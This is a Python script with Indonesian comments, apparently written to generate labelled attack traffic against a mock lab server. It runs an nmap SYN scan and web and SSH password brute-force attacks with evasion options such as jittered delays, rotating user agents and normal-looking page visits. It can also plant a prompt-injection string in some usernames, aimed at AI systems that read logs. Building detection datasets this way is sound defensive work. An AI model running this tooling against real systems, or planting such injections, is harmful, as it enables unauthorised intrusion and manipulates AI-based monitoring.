"""Simulasi serangan ke server tiruan di jaringan lab. Alamat target dikunci di umum.py."""
import argparse
import asyncio
import http.client
import random
import string
import subprocess
from urllib.parse import urlencode

import asyncssh

from klien.umum import AKUN, SERVER, sekarang, tulis_label

PORT_SCAN = 20000  # di luar rentang port sementara Linux, jadi tidak bentrok dengan klien normal
port_sumber: set[int] = set()
UA = ["python-requests/2.32", "curl/8.5.0", "Go-http-client/1.1", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0",
      "Mozilla/5.0 (Linux; Android 14) Chrome/131.0 Mobile"]
NAMA = ["admin", "root", "dosen", "staf", "operator", "test", *AKUN["portal"]]


SISIP = ""  # teks prompt injection yang ditaruh di sebagian username, diisi dari --sisip


def nama() -> str:
    return SISIP if SISIP and random.random() < 0.3 else random.choice(NAMA)


def tebakan() -> str:
    return "x" + "".join(random.choices(string.ascii_letters + string.digits, k=random.randint(4, 20)))


def port_scan(a):
    perintah = ["nmap", "-n", "-Pn", "-sS", "--max-retries", "0", "-g", str(PORT_SCAN), "-p", f"1-{a.jumlah}", SERVER]
    if a.jeda:
        perintah[1:1] = ["--scan-delay", f"{int(a.jeda * 1000)}ms", "--max-parallelism", "1"]
    subprocess.run(perintah, check=True, stdout=subprocess.DEVNULL)
    port_sumber.add(PORT_SCAN)


async def brute_web(a):
    def kirim(i):
        c = http.client.HTTPConnection(SERVER, 80, timeout=10)
        c.connect()
        port_sumber.add(c.sock.getsockname()[1])
        kepala = {"User-Agent": random.choice(UA)}
        if random.random() < a.buka_dulu:  # sebagian alat membuka halaman dulu, seperti pengguna biasa
            c.request("GET", random.choice(["/", "/jadwal", "/krs"]), headers=kepala)
            c.getresponse().read()
        for _ in range(random.randint(1, a.per_koneksi)):
            c.request("POST", "/login", urlencode({"username": nama(), "password": tebakan()}),
                      {"Content-Type": "application/x-www-form-urlencoded", **kepala})
            c.getresponse().read()
        c.close()

    async def coba(i):
        await asyncio.to_thread(kirim, i)
    await ulang(coba, a)


class KlienSSH(asyncssh.SSHClient):
    def connection_made(self, conn):
        port_sumber.add(conn.get_extra_info("sockname")[1])


async def brute_ssh(a):
    async def coba(i):
        try:
            async with asyncssh.connect(SERVER, username=nama(), password=tebakan(), known_hosts=None,
                                        client_keys=None, preferred_auth="password",
                                        client_factory=KlienSSH):
                pass
        except asyncssh.PermissionDenied:
            pass
    await ulang(coba, a)


async def ulang(coba, a):
    if a.jeda:
        for i in range(a.jumlah):
            await coba(i)
            await asyncio.sleep(a.jeda * random.uniform(1 - a.goyang, 1 + a.goyang))
        return
    batas = asyncio.Semaphore(8)

    async def terbatas(i):
        async with batas:
            await coba(i)
    await asyncio.gather(*[terbatas(i) for i in range(a.jumlah)])


p = argparse.ArgumentParser()
p.add_argument("jenis", choices=["port_scan", "brute_web", "brute_ssh"])
p.add_argument("--jumlah", type=int, required=True, help="jumlah port atau percobaan login")
p.add_argument("--jeda", type=float, default=0, help="detik antar percobaan; 0 berarti cepat")
p.add_argument("--goyang", type=float, default=0.3, help="variasi jeda, 0 sampai 1")
p.add_argument("--buka-dulu", type=float, default=0, help="peluang membuka halaman sebelum menebak")
p.add_argument("--per-koneksi", type=int, default=1, help="tebakan maksimal per koneksi")
p.add_argument("--sisip", default="", help="teks prompt injection untuk sebagian username")
a = p.parse_args()
SISIP = a.sisip
mulai = sekarang()
if a.jenis == "port_scan":
    port_scan(a)
else:
    asyncio.run({"brute_web": brute_web, "brute_ssh": brute_ssh}[a.jenis](a))
tulis_label(a.jenis, mulai, sorted(port_sumber),
            laju="lambat" if a.jeda else "cepat", jumlah=a.jumlah, jeda=a.jeda)
